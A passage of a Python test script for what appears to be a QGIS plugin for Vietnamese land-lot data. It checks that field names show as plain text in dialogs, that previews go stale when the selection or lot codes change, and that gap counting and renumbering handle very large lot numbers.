    X.write(p, [X.Sheet("A", [X.Col("malo", "s"), X.Col(f"n{TAG}", "s")], [["A1", "1.234"]])])
    d = TI.ImportDialog(IFACE, lyr, None, p)
    d.log.setChecked(False)
    if d.plan is None:
        d.map_tbl.cellWidget(1, 1).setCurrentIndex(1 + TI.writable(lyr).index(f"n{TAG}"))
    d.preview()
    H.check("27 import: summary with a field name", TAG in d.summary.text() and not draws(d.summary), d.summary.text())
    d.apply()
    H.check("27 import: result with notes about a column", TAG in d.summary.text() and not draws(d.summary),
            d.summary.text())
    BOX.clear()
    d._open(os.path.join(H.W, f"khong_co {TAG}.xlsx"))
    H.check("27 import: box with a file name", len(BOX) == 1 and not draws(BOX[0]), BOX)
    IFACE.mb.clearWidgets()


def t27_pivot():
    lyr = H.layer(["xa:string(20)", f"dt{TAG}:double"], [["A", 1.5]], "Lo27p")
    d = TP.PivotDialog(None, lyr)
    d.k[0].setCurrentIndex(d.k[0].findData("xa"))
    d.area_fld.setChecked(True)
    d.run()
    H.check("27 pivot summary with a field name", TAG in d.summary.text() and not draws(d.summary), d.summary.text())


def t56_cnbd():
    dst = f"DST{TAG}"
    lyr = H.layer(["src:string(200)", f"{dst}:string(254)", "a&b:string(254)"],
                  [["Lo" + TAG, None, None], ["LO" + TAG, None, None], ["7", None, None], ["7", None, None]], "Lo56")
    d = CD.CnbdDialog(IFACE, lyr)
    CD.fill_combo(d.c_src, lyr.fields().names(), "src")
    CD.fill_combo(d.c_dst, lyr.fields().names(), dst)
    d.preview()
    tips = [d.model.data(d.model.index(r, 1), Qt.ItemDataRole.ToolTipRole) for r in range(d.model.rowCount())]
    H.check("56 tooltips: codes as text", len(tips) == 4 and "hoa thường" in tips[0] and not any(draws(t) for t in tips),
            tips)
    H.check("56 plain tooltips unchanged", tips[2] == d.model.row_at(2).note, tips)
    H.check("56 statistics: field name as text", "ô ở DST" in d.stats.text() and not draws(d.stats), d.stats.text())
    d.c_dst.setEditText(f"MOI{TAG}")
    H.check("56 note under the target field", "MOI" in d.dst_note.text() and not draws(d.dst_note), d.dst_note.text())
    CD.fill_combo(d.c_dst, lyr.fields().names(), dst)
    d.preview()
    d.chk_commit.setChecked(False)
    d.chk_log.setChecked(True)
    d.accept()
    H.check("56 message bar: field name as text", "DST" in bar_text() and not bar_draws(), bar_text())
    log = d.result_info["log"]
    H.check("29/59 the message says where the log is", log and os.path.dirname(log) in bar_text(), bar_text())
    # undo of the write works from memory, not from the log: exact old values
    CD.restore(IFACE, lyr.id(), dst, [(1, "Lo" + TAG + "a", "=cũ")], False, "thử")
    H.check("57 “Khôi phục giá trị cũ” gives the exact old value", lyr.getFeature(1)[dst] == "=cũ",
            lyr.getFeature(1)[dst])
    H.check("56 message bar of the restore button", not bar_draws(), bar_text())
    IFACE.mb.clearWidgets()
    d = CD.SttDialog(IFACE, lyr)
    CD.fill_combo(d.c_k1, lyr.fields().names(), dst)
    CD.fill_combo(d.c_k2, lyr.fields().names(), dst, none=CD.NONE)
    d.c_dst.setEditText("STT_moi")
    d.preview()
    H.check("56 STT statistics", "trống" in d.stats.text() and not draws(d.stats), d.stats.text())
    d.reject()


# ------------------------------------------------------------------------------------------- 52: stale lot preview
def t52_scope():
    lyr = H.layer(["k:string(5)", "lo:string(5)", "gc:string(20)"], [["1", "", ""]] * 4, "Lo52")
    IFACE.lyr = lyr
    ids = sorted(f.id() for f in lyr.getFeatures())
    lyr.selectByIds(ids[:2])
    S.set_opt("ln_scope", "all")
    d = LD.LotNumDialog(IFACE, lyr)
    d.c_code.setCurrentIndex(d.c_code.findData("lo"))
    d.preview()
    H.check("52 preview for all lots", d.b_apply.isEnabled() and len(d.plan.changes()) == 4, len(d.plan.changes()))
    lyr.selectByIds(ids[:3])
    H.check("52 selection does not matter for all lots", d.b_apply.isEnabled())
    d.r_sel.setChecked(True)
    H.check("52 all → selected: preview stale", not d.b_apply.isEnabled())
    d.preview()
    H.check("52 preview for the selected lots", d.b_apply.isEnabled() and len(d.plan.changes()) == 3,
            len(d.plan.changes()))
    d.tbl.selectRow(0)                          # looking at a lot of the preview table on the map
    H.pump()
    H.check("52 clicking a row keeps the selection and the preview", d.b_apply.isEnabled()
            and lyr.selectedFeatureCount() == 3, (d.b_apply.isEnabled(), lyr.selectedFeatureCount()))
    lyr.selectByIds(ids[3:])
    H.check("52 selection changed: preview stale", not d.b_apply.isEnabled())
    d.preview()
    d.r_all.setChecked(True)
    H.check("52 selected → all: preview stale", not d.b_apply.isEnabled())
    d.preview()
    d.tbl.selectRow(1)
    H.check("52 all lots: clicking a row selects the lot as before", lyr.selectedFeatureCount() == 1
            and d.b_apply.isEnabled())
    lyr.startEditing()
    lyr.changeAttributeValue(ids[0], 2, "ghi chú")
    H.check("52 an unrelated field does not matter", d.b_apply.isEnabled())
    lyr.changeAttributeValue(ids[0], 1, "9")
    H.check("52/23 lot code edited since the preview: stale", not d.b_apply.isEnabled())
    d.preview()
    out = d.apply()
    H.check("52 the write still works", out.get("written") == 3 and lyr.getFeature(ids[0])["lo"] == "9", out)
    lyr.rollBack()
    d.reject()
    lyr.selectByIds(ids[:1])                    # the closed dialog does not follow the layer any more
    H.pump()


# ------------------------------------------------------------------------------------------- 18: huge lot numbers
def lots(codes):
    return [LN.Lot(i + 1, ("1",), LN.parse(c), i * 10.0, 0.0, 5, 5, 1.0) for i, c in enumerate(codes)]


def t18_gaps():
    p = LN.plan(lots(["1", "2", "5", "9", "0A", ""]), "check")
    g = p.groups[("1",)]
    H.check("18 ordinary data: exact gaps", g.gaps == [3, 4, 6, 7, 8] and getattr(g, "n_gaps", None) == 5, g)
    p = LN.plan(lots(["1", "4", "", "", "", "6"]), "fill_gaps")
    H.check("18 ordinary data: gaps filled first", [r.new for r in p.rows] == ["1", "4", "2", "3", "5", "6"],
            [r.new for r in p.rows])
    p = LN.plan(lots(["1", "3000000"]), "check")
    g = p.groups[("1",)]
    ok = H.check("18 large number: the list stays small, the count is right",
                 len(g.gaps) <= 1_000_000 and g.gaps[:3] == [2, 3, 4] and getattr(g, "n_gaps", None) == 2999998, len(g.gaps))
    if not ok:
        return                                  # the next numbers would need tens of gigabytes
    big = 1234567890
    for mode in ("check", "keep_next", "fill_gaps", "renumber"):
        t = time.time()
        p = LN.plan(lots(["1", str(big), "", ""]), mode)
        new = [r.new for r in p.rows]
        want = {"check": ["1", str(big), "", ""], "keep_next": ["1", str(big), str(big + 1), str(big + 2)],
                "fill_gaps": ["1", str(big), "2", "3"], "renumber": ["1", "2", "3", "4"]}[mode]
        H.check(f"18 {mode} with {big}", new == want and time.time() - t < 2, (new, time.time() - t))
    H.check("18 next numbers", LN.next_numbers([LN.parse(str(big))], 2, True) == [1, 2])
    lyr = H.layer(["lo:string(20)"], [["1"], [str(big)], [""]], "Lo18")
    d = LD.LotNumDialog(IFACE, lyr)
    d.c_code.setCurrentIndex(d.c_code.findData("lo"))
    d.cb_map.setChecked(False)
    d.preview()
    H.check("18 the dialog shows the real count", f"số trống giữa dãy: {big - 2} ·" in d.sum.text(), d.sum.text())
    d.reject()


for _name, _fn in list(globals().items()):
    if _name.startswith("t") and _name[1:2].isdigit() and callable(_fn):
        H.run(_name, _fn)
H.check("(core of the CNBD dialog loaded)", hasattr(C, "plan_cnbd"))
H.done()
